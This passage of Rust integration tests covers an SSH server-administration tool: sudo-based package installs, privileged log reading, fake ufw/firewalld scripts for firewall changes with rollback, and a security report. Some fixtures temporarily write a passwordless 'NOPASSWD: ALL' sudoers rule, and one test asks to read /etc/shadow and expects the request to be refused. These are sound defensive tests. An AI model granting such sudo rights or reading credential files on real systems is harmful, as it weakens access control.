    assert!(h.has_data && h.samples >= 1 && h.points[0].mem.is_some() && !h.points[0].disks.is_empty(), "{h:?}");
    assert!(st2.last_age.is_some_and(|a| a < 120), "{st2:?}");
    // installing again changes nothing and works
    let again = rt().block_on(ess_ssh::rec_install(&fx.server, &fx.key, &[], Some(SUDO_PW), t)).unwrap();
    assert!(again.ok, "{again:?}");
    // the recorder's data is readable by the ordinary login user, and nobody else can write to it
    let r = remove(true);
    assert!(r.ok && r.detail.contains("남겨"), "{r:?}");
    let st3 = status();
    assert!(!st3.installed && st3.sched.is_empty() && st3.files >= 1, "data kept: {st3:?}");
    let r = remove(false);
    assert!(r.ok);
    let st4 = status();
    let left = || {
        let sh = |c: &str| std::process::Command::new("sh").arg("-c").arg(c).output().map(|o| String::from_utf8_lossy(&[o.stdout, o.stderr].concat()).into_owned()).unwrap_or_default();
        format!("id: {} | processes: {} | dir: {}", sh("id ess-rec 2>&1"), sh("ps -u ess-rec -o pid,args 2>&1"), sh("ls -la /var/lib/ess-rec 2>&1"))
    };
    assert!(!st4.installed && st4.files == 0 && !user_exists() && !std::path::Path::new("/var/lib/ess-rec").exists(), "{st4:?} {}", left());
}

#[test]
fn tools_are_installed_through_sudo_and_failures_are_told() {
    use ess_ssh::Admin;
    let Some(fx) = change_fixture() else { return };
    if std::process::Command::new("apt-get").arg("--version").output().is_err() {
        return;
    }
    let pkgs = vec!["ncdu".to_string()];
    let cmds = vec!["ncdu".to_string()];
    let t = Timeouts::default();
    let go = |pw: Option<&str>, pk: &[String], cm: &[String]| {
        rt().block_on(ess_ssh::install_packages(&fx.server, &fx.key, &[], pw, "apt", pk, cm, t.connect)).unwrap()
    };
    sh("apt-get remove -y -q ncdu >/dev/null 2>&1; true");
    // Without or with a wrong sudo password nothing is installed and the reason is plain.
    let r = go(None, &pkgs, &cmds);
    assert!(!r.ok && matches!(r.admin, Admin::NeedPassword), "{:?}", r.admin);
    let r = go(Some("wrong"), &pkgs, &cmds);
    assert!(!r.ok && matches!(r.admin, Admin::WrongPassword));
    assert!(!std::path::Path::new("/usr/bin/ncdu").exists());
    // A package that does not exist is reported as missing, with the manager's own words.
    let r = go(Some(SUDO_PW), &["ess-no-such-package".to_string()], &["ess-no-such-package".to_string()]);
    assert!(!r.ok && r.missing == ["ess-no-such-package"] && !r.log.is_empty(), "{r:?}");
    // The real thing.
    let r = go(Some(SUDO_PW), &pkgs, &cmds);
    assert!(r.ok && r.have == ["ncdu"], "{r:?}");
    assert!(std::path::Path::new("/usr/bin/ncdu").exists());
    sh("apt-get remove -y -q ncdu >/dev/null 2>&1; true");
}

#[test]
fn a_server_whose_sudo_needs_no_password_is_read_as_administrator_without_asking() {
    use ess_ssh::{LogQuery, LogSince, LogSource};
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let secret = format!("/var/log/ess-logtest-nopw-{}.log", std::process::id());
    std::fs::write(&secret, "secret line 1\n").unwrap();
    sh(&format!("chmod 600 {secret}; chown root:root {secret}"));
    let q = LogQuery { source: LogSource::File(secret.clone()), lines: 5, priority: None, since: LogSince::All };
    // the sandbox and cloud images: sudo without a password for this account
    let rule = format!("/etc/sudoers.d/ess-test-nopw-{}", fx.sshd.user);
    std::fs::write(&rule, format!("{} ALL=(ALL) NOPASSWD: ALL\n", fx.sshd.user)).unwrap();
    sh(&format!("chmod 440 {rule}"));
    let r = rt().block_on(ess_ssh::fetch_logs(&fx.server, &fx.key, &[], None, &q, t));
    std::fs::remove_file(&rule).ok();
    std::fs::remove_file(&secret).ok();
    let r = r.unwrap();
    assert!(r.privileged && r.lines == vec!["secret line 1"], "read as administrator with no password given: {r:?}");
}

#[test]
fn the_admin_check_tells_a_passwordless_sudoer_from_one_that_asks_and_from_no_sudoer() {
    use ess_ssh::Admin;
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let probe = |pw: Option<&str>| rt().block_on(ess_ssh::admin_probe(&fx.server, &fx.key, &[], pw, t)).unwrap();

    // the fixture account is a sudoer that has to give a password
    assert_eq!(probe(None), Admin::NeedPassword);
    assert_eq!(probe(Some("not-the-sudo-password")), Admin::WrongPassword);
    assert_eq!(probe(Some(SUDO_PW)), Admin::Sudo);

    // NOPASSWD: administrator with nothing kept, and a password that is kept anyway is not needed
    let rule = format!("/etc/sudoers.d/ess-test-nopw-{}", fx.sshd.user);
    std::fs::write(&rule, format!("{} ALL=(ALL) NOPASSWD: ALL\n", fx.sshd.user)).unwrap();
    sh(&format!("chmod 440 {rule}"));
    let (none, stale) = (probe(None), probe(Some("not-the-sudo-password")));
    std::fs::remove_file(&rule).ok();
    assert_eq!((none, stale), (Admin::Sudo, Admin::Sudo));
}

#[test]
fn logs_are_listed_and_read_with_and_without_administrator_rights() {
    use ess_ssh::{LogQuery, LogSince, LogSource};
    let Some(fx) = change_fixture() else { return };
    let t = Timeouts::default();
    let open = format!("/var/log/ess-logtest-open-{}.log", std::process::id());
    let secret = format!("/var/log/ess-logtest-secret-{}.log", std::process::id());
    std::fs::write(&open, (1..=10).map(|i| format!("open line {i}\n")).collect::<String>()).unwrap();
    std::fs::write(&secret, "secret line 1\nsecret line 2\n").unwrap();
    sh(&format!("chmod 644 {open}; chmod 600 {secret}; chown root:root {secret}"));
    let q = |f: &str, n: u32| LogQuery { source: LogSource::File(f.to_string()), lines: n, priority: None, since: LogSince::All };

    let src = rt().block_on(ess_ssh::log_sources(&fx.server, &fx.key, &[], t)).unwrap();
    assert!(src.files.contains(&open), "the readable log file is offered: {:?}", src.files.len());
    assert!(!src.root);

    // newest lines only
    let r = rt().block_on(ess_ssh::fetch_logs(&fx.server, &fx.key, &[], None, &q(&open, 3), t)).unwrap();
    assert_eq!(r.lines, vec!["open line 8", "open line 9", "open line 10"]);
    assert!(!r.privileged);

    // a root-only file: not readable as the login user, readable with the sudo password
    let r = rt().block_on(ess_ssh::fetch_logs(&fx.server, &fx.key, &[], None, &q(&secret, 10), t)).unwrap();
    assert!(r.lines.iter().any(|l| l.contains("Permission denied")) && !r.lines.iter().any(|l| l.contains("secret line")), "{:?}", r.lines);
    let r = rt().block_on(ess_ssh::fetch_logs(&fx.server, &fx.key, &[], Some(SUDO_PW), &q(&secret, 10), t)).unwrap();
    assert!(r.privileged && r.lines == vec!["secret line 1", "secret line 2"], "{r:?}");

    // a wrong password is reported, not guessed around
    let r = rt().block_on(ess_ssh::fetch_logs(&fx.server, &fx.key, &[], Some("wrong"), &q(&secret, 10), t)).unwrap();
    assert!(matches!(r.admin, ess_ssh::Admin::WrongPassword) && r.lines.is_empty() && r.note.is_some());

    // a missing file and a path outside /var/log
    let r = rt().block_on(ess_ssh::fetch_logs(&fx.server, &fx.key, &[], None, &q("/var/log/ess-no-such-file.log", 5), t)).unwrap();
    assert!(r.note.as_deref().unwrap().contains("찾지 못"));
    assert!(rt().block_on(ess_ssh::fetch_logs(&fx.server, &fx.key, &[], None, &q("/etc/shadow", 5), t)).is_err());

    std::fs::remove_file(&open).ok();
    std::fs::remove_file(&secret).ok();
}

// ---- firewall (ufw / firewalld), with stand-in programs on the server ------------------------------

/// A stateful stand-in for `ufw`: rules and the on/off flag live in files of its own state dir (which
/// is also what the app backs up and restores as `/etc/ufw`).
const FAKE_UFW: &str = r#"#!/bin/sh
ST='@ST@'
rules="$ST/rules"; active="$ST/active"
[ -f "$rules" ] || : > "$rules"
if [ "$1" = --force ]; then shift; fi
# the words of a rule -> $to and $src, as the listing shows them
line() {
  proto=; src=Anywhere
  if [ "$1" = proto ]; then proto=$2; shift; shift; fi
  if [ "$1" = from ]; then src=$2; port=$6
  else spec=$1; port=${spec%/*}; case "$spec" in */*) proto=${spec#*/} ;; esac; fi
  if [ -n "$proto" ]; then to="$port/$proto"; else to="$port"; fi
}
case "$1" in
  status)
    if [ -f "$active" ]; then st=active; else st=inactive; fi
    echo "Status: $st"
    if [ "$st" = active ]; then
      if [ "$2" = numbered ]; then
        echo; echo "     To                         Action      From"; echo "     --                         ------      ----"
        n=0; while IFS='|' read -r to act from; do n=$((n+1)); printf '[%2d] %-26s %-11s %s\n' "$n" "$to" "$act" "$from"; done < "$rules"
      elif [ "$2" = verbose ]; then echo "Logging: on (low)"; echo "Default: deny (incoming), allow (outgoing), disabled (routed)"; fi
    fi ;;
  --help) echo " prepend RULE                    prepend RULE" ;;
  allow|deny|prepend)
    first=; if [ "$1" = prepend ]; then first=1; shift; fi
    verb=$1; shift; line "$@"
    if [ "$verb" = allow ]; then act="ALLOW IN"; else act="DENY IN"; fi
    if grep -q "^$to|[A-Z]* IN|$src\$" "$rules"; then echo "Skipping adding existing rule"
    elif [ -n "$first" ]; then { echo "$to|$act|$src"; cat "$rules"; } > "$rules.new"; cat "$rules.new" > "$rules"; echo "Rule inserted"
    else echo "$to|$act|$src" >> "$rules"; echo "Rule added"; fi ;;
  delete)
    case "$2" in
      allow|deny|reject|limit)
        act=$(echo "$2" | tr a-z A-Z); shift 2; line "$@"
        if grep -qxF "$to|$act IN|$src" "$rules"; then grep -vxF "$to|$act IN|$src" "$rules" > "$rules.new"; cat "$rules.new" > "$rules"; echo "Rule deleted"
        else echo "Could not delete non-existent rule"; fi
        exit 0 ;;
    esac
    n=$2; total=$(wc -l < "$rules")
    if [ "$n" -lt 1 ] || [ "$n" -gt "$total" ]; then echo "ERROR: Could not find rule '$n'"; exit 1; fi
    sed -i "${n}d" "$rules"; echo "Rule deleted" ;;
  enable) : > "$active"; echo "Firewall is active and enabled on system startup" ;;
  disable) rm -f "$active"; echo "Firewall stopped and disabled on system startup" ;;
  reload) echo "Firewall reloaded" ;;
  *) echo "ERROR: unknown command"; exit 1 ;;
esac
"#;

/// A stand-in `ufw` that, like the real one, keeps its rules in `user.rules` / `user6.rules` (one
/// `### tuple ###` block per rule, in priority order) and lists them from there.
const FAKE_UFW_FILES: &str = r#"#!/bin/sh
ST='@ST@'
if [ "$1" = --force ]; then shift; fi
rows() { [ -f "$1" ] || return 0; awk -v suf="$2" '/^### tuple ###/{ to=$6; if ($5!="any") to=to "/" $5; act=($4=="allow")?"ALLOW IN":"DENY IN"; src=$9; if (src=="0.0.0.0/0"||src=="::/0") src="Anywhere"; if (suf!="") { to=to " (v6)"; if (src=="Anywhere") src="Anywhere (v6)" } print to "|" act "|" src }' "$1"; }
case "$1" in
  status)
    if [ -f "$ST/active" ]; then echo "Status: active"; else echo "Status: inactive"; exit 0; fi
    if [ "$2" = numbered ]; then
      echo; echo "     To                         Action      From"; echo "     --                         ------      ----"
      { rows "$ST/user.rules" ""; rows "$ST/user6.rules" v6; } | { n=0; while IFS='|' read -r to act from; do n=$((n+1)); printf '[%2d] %-26s %-11s %s\n' "$n" "$to" "$act" "$from"; done; }
    elif [ "$2" = verbose ]; then echo "Default: deny (incoming), allow (outgoing), disabled (routed)"; fi ;;
  reload) echo "Firewall reloaded" ;;
  enable) : > "$ST/active"; echo "Firewall is active" ;;
  disable) rm -f "$ST/active"; echo "Firewall stopped" ;;
  *) echo "ERROR: unknown command"; exit 1 ;;
esac
"#;

/// A stand-in `firewall-cmd` + `systemctl` with a runtime and a permanent configuration.
const FAKE_FIREWALLD: &str = r#"#!/bin/sh
ST='@ST@'
R="$ST/run"; P="$ST/perm"
mkdir -p "$R" "$P"
for f in services ports rich; do [ -f "$R/$f" ] || : > "$R/$f"; [ -f "$P/$f" ] || : > "$P/$f"; done
running() { [ -f "$ST/running" ]; }
case "$1" in
  --state) if running; then echo running; else echo "not running"; exit 252; fi ;;
  --list-services) running || exit 252; tr '\n' ' ' < "$R/services"; echo ;;
  --list-ports) running || exit 252; tr '\n' ' ' < "$R/ports"; echo ;;
  --list-rich-rules) running || exit 252; cat "$R/rich" ;;
  --add-port=*) v=${1#--add-port=}; grep -qxF "$v" "$R/ports" || echo "$v" >> "$R/ports"; echo success ;;
  --remove-port=*) v=${1#--remove-port=}; grep -vxF "$v" "$R/ports" > "$R/ports.n"; mv "$R/ports.n" "$R/ports"; echo success ;;
  --query-port=*) v=${1#--query-port=}; grep -qxF "$v" "$R/ports" && echo yes || { echo no; exit 1; } ;;
  --add-service=*) v=${1#--add-service=}; grep -qxF "$v" "$R/services" || echo "$v" >> "$R/services"; echo success ;;
  --remove-service=*) v=${1#--remove-service=}; grep -vxF "$v" "$R/services" > "$R/services.n"; mv "$R/services.n" "$R/services"; echo success ;;
  --query-service=*) v=${1#--query-service=}; grep -qxF "$v" "$R/services" && echo yes || { echo no; exit 1; } ;;
  --add-rich-rule=*) v=${1#--add-rich-rule=}; grep -qxF "$v" "$R/rich" || echo "$v" >> "$R/rich"; echo success ;;
  --remove-rich-rule=*) v=${1#--remove-rich-rule=}; grep -vxF "$v" "$R/rich" > "$R/rich.n"; mv "$R/rich.n" "$R/rich"; echo success ;;
  --query-rich-rule=*) v=${1#--query-rich-rule=}; grep -qxF "$v" "$R/rich" && echo yes || { echo no; exit 1; } ;;
  --reload) running || exit 252; for f in services ports rich; do cp "$P/$f" "$R/$f"; done; echo success ;;
  --runtime-to-permanent) for f in services ports rich; do cp "$R/$f" "$P/$f"; done; echo success ;;
  *) echo "usage error"; exit 2 ;;
esac
"#;

// `enable` and `disable` only change the start at boot: on Debian 9 `--now` does nothing for firewalld.
const FAKE_SYSTEMCTL: &str = r#"#!/bin/sh
ST='@ST@'
[ "$2" = firewalld ] || exit 0
case "$1" in
  start) if [ ! -f "$ST/running" ]; then : > "$ST/running"; for f in services ports rich; do cp "$ST/perm/$f" "$ST/run/$f" 2>/dev/null; done; fi ;;
  stop) rm -f "$ST/running" ;;
esac
exit 0
"#;

struct FwFx {
    fx: ChangeFx,
    paths: ess_ssh::FwPaths,
    state: String,
}

fn write_exe(path: &str, text: &str, state: &str) {
    std::fs::write(path, text.replace("@ST@", state)).unwrap();
    sh(&format!("chmod 755 {path}"));
}

fn fw_fixture(scripts: &[(&str, &str)]) -> Option<FwFx> {
    let fx = change_fixture()?;
    let d = fx.sshd._dir.path().display().to_string();
    let (bin, state) = (format!("{d}/fwbin"), format!("{d}/fwstate"));
    std::fs::create_dir_all(&bin).unwrap();
    std::fs::create_dir_all(&state).unwrap();
    for (name, text) in scripts {
        write_exe(&format!("{bin}/{name}"), text, &state);
    }
    let paths = ess_ssh::FwPaths { backup_dir: format!("{d}/fw-backup"), ufw_dir: state.clone(), bin_dir: bin, ssh_ports: "22 2222".into(), restore_after_secs: restore_secs(), ..Default::default() };
    Some(FwFx { fx, paths, state })
}

fn fw_status(f: &FwFx, pw: Option<&str>) -> ess_ssh::FirewallStatus {
    rt().block_on(ess_ssh::firewall_status_with(&f.paths, &f.fx.server, &f.fx.key, &[], pw, Timeouts::default())).unwrap()
}

fn fw_change(f: &FwFx, verify_with: Option<&ess_core::model::KeyEntry>, pw: Option<&str>, backend: ess_ssh::FwBackend, action: ess_ssh::FwAction) -> ess_ssh::ChangeReport {
    rt().block_on(ess_ssh::firewall_change_with(&f.paths, &f.fx.server, &f.fx.key, verify_with, &[], pw, backend, &action, Timeouts::default())).unwrap()
}

fn rules_text(f: &FwFx) -> String {
    std::fs::read_to_string(format!("{}/rules", f.state)).unwrap_or_default()
}

#[test]
fn the_ufw_firewall_is_read_and_changed_with_the_safety_net() {
    use ess_ssh::{ChangeOutcome, FwAction, FwBackend, FwDeleteItem};
    let Some(f) = fw_fixture(&[("ufw", FAKE_UFW)]) else { return };
    let allow = |port: &str, proto: &str, from: Option<&str>| FwAction::Allow { port: port.into(), proto: proto.into(), from: from.map(String::from) };

    // Without administrator rights nothing is shown or changed.
    let st = fw_status(&f, None);
    assert!(st.backend.is_none() && st.rules.is_empty() && st.note.is_some(), "{st:?}");
    let r = fw_change(&f, None, None, FwBackend::Ufw, FwAction::Enable);
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert!(!std::path::Path::new(&format!("{}/active", f.state)).exists());

    let st = fw_status(&f, Some(SUDO_PW));
    assert_eq!(st.backend, Some(FwBackend::Ufw));
    assert!(!st.active && st.rules.is_empty() && st.ssh_ports == vec![22, 2222], "{st:?}");

    // Turning it on first allows sshd's ports.
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, FwAction::Enable);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let st = fw_status(&f, Some(SUDO_PW));
    assert!(st.active && st.default_in.as_deref() == Some("deny"), "{st:?}");
    let to: Vec<&str> = st.rules.iter().map(|r| r.to.as_str()).collect();
    assert_eq!(to, ["22/tcp", "2222/tcp"], "{st:?}");
    settle(&f.fx);

    // Allow a port for a network only, and another for everyone.
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, allow("3306", "tcp", Some("192.168.0.0/24")));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, allow("80", "any", None));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let st = fw_status(&f, Some(SUDO_PW));
    let line = |t: &str| st.rules.iter().find(|r| r.to == t).unwrap_or_else(|| panic!("no rule {t}: {st:?}")).clone();
    assert_eq!(line("3306/tcp").from, "192.168.0.0/24");
    assert_eq!(line("80").from, "Anywhere");

    // A change that locks the login check out is undone at once: the old rules are back.
    let before = rules_text(&f);
    let bogus = ess_core::keys::new_password_entry("bogus", "not-the-password", 1).unwrap();
    let r = fw_change(&f, Some(&bogus), Some(SUDO_PW), FwBackend::Ufw, FwAction::Deny { port: "8080".into(), proto: "tcp".into(), from: None });
    assert_eq!(r.outcome, ChangeOutcome::RolledBack, "{r:?}");
    assert_eq!(rules_text(&f), before, "rules restored");
    assert!(std::path::Path::new(&format!("{}/active", f.state)).exists(), "still on, as before");
    settle(&f.fx);

    // Deleting checks that the rule is still what the user saw, and goes from the highest number.
    let st = fw_status(&f, Some(SUDO_PW));
    let r80 = st.rules.iter().find(|r| r.to == "80").unwrap();
    let r3306 = st.rules.iter().find(|r| r.to == "3306/tcp").unwrap();
    let stale = FwAction::Delete { items: vec![FwDeleteItem { id: r80.id.clone(), expect: "9999/tcp ALLOW IN Anywhere".into() }] };
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, stale);
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert_eq!(rules_text(&f), before, "nothing deleted when the text differs");
    let both = FwAction::Delete { items: vec![FwDeleteItem { id: r80.id.clone(), expect: r80.text.clone() }, FwDeleteItem { id: r3306.id.clone(), expect: r3306.text.clone() }] };
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, both);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert_eq!(rules_text(&f).lines().count(), 2, "only the two ssh rules are left: {}", rules_text(&f));
    settle(&f.fx);

    // Turning it off again.
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, FwAction::Disable);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(!fw_status(&f, Some(SUDO_PW)).active);
    // A rejected command (unknown rule number) reports why and leaves things as they were.
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, FwAction::Delete { items: vec![FwDeleteItem { id: "9".into(), expect: "x".into() }] });
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
}

#[test]
fn ufw_rules_are_put_in_a_new_order_through_the_rules_files() {
    use ess_ssh::{ChangeOutcome, FwAction, FwBackend, FwDeleteItem};
    let Some(f) = fw_fixture(&[("ufw", FAKE_UFW_FILES)]) else { return };
    let tuple = |act: &str, proto: &str, port: &str, src: &str, any: &str| format!("### tuple ### {act} {proto} {port} {any} any {src} in\n-A ufw-user-input -p {proto} --dport {port} -j {}\n\n", if act == "allow" { "ACCEPT" } else { "DROP" });
    let file = |blocks: &[String]| format!("*filter\n:ufw-user-input - [0:0]\n\n### RULES ###\n\n{}### END RULES ###\n\n### LOGGING ###\nCOMMIT\n", blocks.concat());
    let v4 = [tuple("allow", "tcp", "22", "0.0.0.0/0", "0.0.0.0/0"), tuple("allow", "tcp", "80", "0.0.0.0/0", "0.0.0.0/0"), tuple("deny", "tcp", "3306", "10.0.0.9", "0.0.0.0/0")];
    let v6 = [tuple("allow", "tcp", "22", "::/0", "::/0"), tuple("allow", "tcp", "80", "::/0", "::/0")];
    let (u4, u6) = (format!("{}/user.rules", f.state), format!("{}/user6.rules", f.state));
    std::fs::write(&u4, file(&v4)).unwrap();
    std::fs::write(&u6, file(&v6)).unwrap();
    std::fs::write(format!("{}/active", f.state), "").unwrap();
    let (orig4, orig6) = (std::fs::read_to_string(&u4).unwrap(), std::fs::read_to_string(&u6).unwrap());

    let st = fw_status(&f, Some(SUDO_PW));
    assert!(st.active && st.rules.len() == 5, "{st:?}");
    let item = |i: usize| FwDeleteItem { id: st.rules[i].id.clone(), expect: st.rules[i].text.clone() };
    let items = |idx: &[usize]| idx.iter().map(|i| item(*i)).collect::<Vec<_>>();
    let order = |f: &FwFx| fw_status(f, Some(SUDO_PW)).rules.iter().map(|r| format!("{}{}", r.to, if r.v6 { "6" } else { "" })).collect::<Vec<_>>().join(" ");
    assert_eq!(order(&f), "22/tcp 80/tcp 3306/tcp 22/tcp6 80/tcp6");

    // A listing that changed since it was shown is refused and nothing is touched.
    let mut stale = items(&[2, 0, 1]);
    stale[0].expect = "9999/tcp ALLOW IN Anywhere".into();
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, FwAction::Reorder { v4: stale, v6: items(&[3, 4]) });
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    assert_eq!(std::fs::read_to_string(&u4).unwrap(), orig4);
    // So is a list that leaves a rule out (a rule added meanwhile would be lost).
    let short = FwAction::Reorder { v4: items(&[2, 0]), v6: items(&[3, 4]) };
    assert!(rt().block_on(ess_ssh::firewall_change_with(&f.paths, &f.fx.server, &f.fx.key, None, &[], Some(SUDO_PW), FwBackend::Ufw, &short, Timeouts::default())).is_err());
    assert_eq!(std::fs::read_to_string(&u4).unwrap(), orig4);

    // A change that cuts the login check off is undone: both files are as they were.
    let bogus = ess_core::keys::new_password_entry("bogus", "not-the-password", 1).unwrap();
    let r = fw_change(&f, Some(&bogus), Some(SUDO_PW), FwBackend::Ufw, FwAction::Reorder { v4: items(&[2, 0, 1]), v6: items(&[3, 4]) });
    assert_eq!(r.outcome, ChangeOutcome::RolledBack, "{r:?}");
    assert_eq!((std::fs::read_to_string(&u4).unwrap(), std::fs::read_to_string(&u6).unwrap()), (orig4.clone(), orig6.clone()));
    settle(&f.fx);

    // IPv4 only: the deny moves to the front; the IPv6 file is not rewritten.
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, FwAction::Reorder { v4: items(&[2, 0, 1]), v6: items(&[3, 4]) });
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert_eq!(std::fs::read_to_string(&u4).unwrap(), file(&[v4[2].clone(), v4[0].clone(), v4[1].clone()]), "blocks moved whole");
    assert_eq!(std::fs::read_to_string(&u6).unwrap(), orig6);
    assert_eq!(order(&f), "3306/tcp 22/tcp 80/tcp 22/tcp6 80/tcp6");
    settle(&f.fx);

    // Both families at once, from the listing as it is now.
    let st = fw_status(&f, Some(SUDO_PW));
    let item = |i: usize| FwDeleteItem { id: st.rules[i].id.clone(), expect: st.rules[i].text.clone() };
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Ufw, FwAction::Reorder { v4: vec![item(1), item(2), item(0)], v6: vec![item(4), item(3)] });
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert_eq!(order(&f), "22/tcp 80/tcp 3306/tcp 80/tcp6 22/tcp6");
    assert_eq!(std::fs::read_to_string(&u6).unwrap(), file(&[v6[1].clone(), v6[0].clone()]));
}

#[test]
fn the_firewalld_firewall_keeps_changes_only_after_the_login_check() {
    use ess_ssh::{ChangeOutcome, FwAction, FwBackend, FwDeleteItem};
    let Some(f) = fw_fixture(&[("firewall-cmd", FAKE_FIREWALLD), ("systemctl", FAKE_SYSTEMCTL)]) else { return };
    let read = |dir: &str, file: &str| std::fs::read_to_string(format!("{}/{dir}/{file}", f.state)).unwrap_or_default();
    // firewalld is running with the ssh service allowed, in memory and on disk.
    std::fs::create_dir_all(format!("{}/run", f.state)).unwrap();
    std::fs::create_dir_all(format!("{}/perm", f.state)).unwrap();
    for d in ["run", "perm"] {
        std::fs::write(format!("{}/{d}/services", f.state), "ssh\n").unwrap();
    }
    std::fs::write(format!("{}/running", f.state), "").unwrap();
    let allow = |port: &str, proto: &str, from: Option<&str>| FwAction::Allow { port: port.into(), proto: proto.into(), from: from.map(String::from) };

    let st = fw_status(&f, Some(SUDO_PW));
    assert_eq!(st.backend, Some(FwBackend::Firewalld));
    assert!(st.active && st.rules.len() == 1 && st.rules[0].id == "service:ssh", "{st:?}");

    // Allowed: live and kept (written to the permanent configuration after the check).
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Firewalld, allow("443", "tcp", None));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(read("run", "ports").contains("443/tcp") && read("perm", "ports").contains("443/tcp"));
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Firewalld, allow("3306", "tcp", Some("10.0.0.0/8")));
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    let st = fw_status(&f, Some(SUDO_PW));
    let rich = st.rules.iter().find(|r| r.id.starts_with("rich:")).unwrap_or_else(|| panic!("{st:?}"));
    assert_eq!((rich.to.as_str(), rich.action.as_str(), rich.from.as_str()), ("3306/tcp", "ALLOW", "10.0.0.0/8"));
    settle(&f.fx);

    // The login check fails: the in-memory change is dropped by a reload, the permanent file never got it.
    let bogus = ess_core::keys::new_password_entry("bogus", "not-the-password", 1).unwrap();
    let r = fw_change(&f, Some(&bogus), Some(SUDO_PW), FwBackend::Firewalld, allow("8080", "tcp", None));
    assert_eq!(r.outcome, ChangeOutcome::RolledBack, "{r:?}");
    assert!(!read("run", "ports").contains("8080") && !read("perm", "ports").contains("8080"));
    assert!(read("run", "ports").contains("443/tcp"), "earlier, kept changes survive the reload");
    settle(&f.fx);

    // Deleting uses the rule ids from the listing; one that is gone is reported, not guessed at.
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Firewalld, FwAction::Delete { items: vec![FwDeleteItem { id: "port:443/tcp".into(), expect: String::new() }, FwDeleteItem { id: rich.id.clone(), expect: String::new() }] });
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(!read("run", "ports").contains("443") && !read("perm", "ports").contains("443") && read("perm", "rich").trim().is_empty());
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Firewalld, FwAction::Delete { items: vec![FwDeleteItem { id: "port:443/tcp".into(), expect: String::new() }] });
    assert_eq!(r.outcome, ChangeOutcome::NotApplied, "{r:?}");
    settle(&f.fx);

    // Switching it off, then on again (sshd's ports are allowed before it starts filtering).
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Firewalld, FwAction::Disable);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(!fw_status(&f, Some(SUDO_PW)).active);
    settle(&f.fx);
    let r = fw_change(&f, None, Some(SUDO_PW), FwBackend::Firewalld, FwAction::Enable);
    assert_eq!(r.outcome, ChangeOutcome::Applied, "{r:?}");
    assert!(fw_status(&f, Some(SUDO_PW)).active);
    assert!(read("perm", "ports").contains("22/tcp") && read("perm", "ports").contains("2222/tcp"), "ssh ports kept: {}", read("perm", "ports"));
}

#[test]
fn the_security_report_reads_a_real_server_and_says_what_it_could_not_check() {
    use ess_ssh::{Admin, Grade};
    let Some(f) = change_fixture() else { return };
    let user = f.sshd.user.clone();
    // a sudo rule without a password, which the report must point out
    let nopw = format!("/etc/sudoers.d/ess-test-nopw-{user}");
    std::fs::write(&nopw, format!("{user} ALL=(ALL) NOPASSWD: /usr/bin/ess-report-test\n")).unwrap();
    sh(&format!("chmod 440 {nopw}"));
    let report = |pw: Option<&str>| rt().block_on(ess_ssh::security_report(&f.server, &f.key, &[], pw, Timeouts::default())).unwrap();
    let grade = |r: &ess_ssh::SecurityReport, sec: &str, needle: &str| r.sections.iter().find(|s| s.id == sec).and_then(|s| s.checks.iter().find(|c| c.title.contains(needle))).map(|c| c.grade);

    // (the KISA items bring the file and service sections; the password section is there even where passwords are refused)
    let wanted = ["ssh", "firewall", "accounts", "password", "login", "files", "services", "updates", "ports", "system"];

    // With the sudo password everything is read.
    let r = report(Some(SUDO_PW));
    assert!(r.privileged && r.admin == Admin::Sudo, "{:?} {:?}", r.admin, r.notes);
    // (the database section appears only on a machine that has a database, which this one may)
    assert_eq!(r.sections.iter().map(|s| s.id.as_str()).filter(|id| *id != "db").collect::<Vec<_>>(), wanted);
    if let Some(db) = r.sections.iter().find(|s| s.id == "db") {
        eprintln!("db section on this machine: {:?}", db.checks.iter().map(|c| (c.grade, c.title.as_str())).collect::<Vec<_>>());
        assert!(db.checks.iter().all(|c| c.evidence.is_some()), "{db:#?}");
    }
    assert!(r.os.is_some() && r.kernel.is_some());
    assert_eq!(grade(&r, "accounts", "정해진 명령만 sudo"), Some(Grade::Info), "a NOPASSWD rule for one harmless command is only noted: {:#?}", r.sections[2]);
    assert!(r.sections[2].checks.iter().any(|c| c.detail.contains("ess-report-test")));
    assert!(grade(&r, "accounts", "비어 있는 계정을 확인하지").is_none(), "shadow was readable as root");
    assert!(r.sections.iter().flat_map(|s| &s.checks).all(|c| c.grade != Grade::Unknown || c.title.contains("확인하지") || c.title.contains("알 수 없") || c.title.contains("못합니다") || c.title.contains("읽지 못")), "unknowns are always worded as such");
    // the account inventory finds the login user, with the very key ESS logged in with
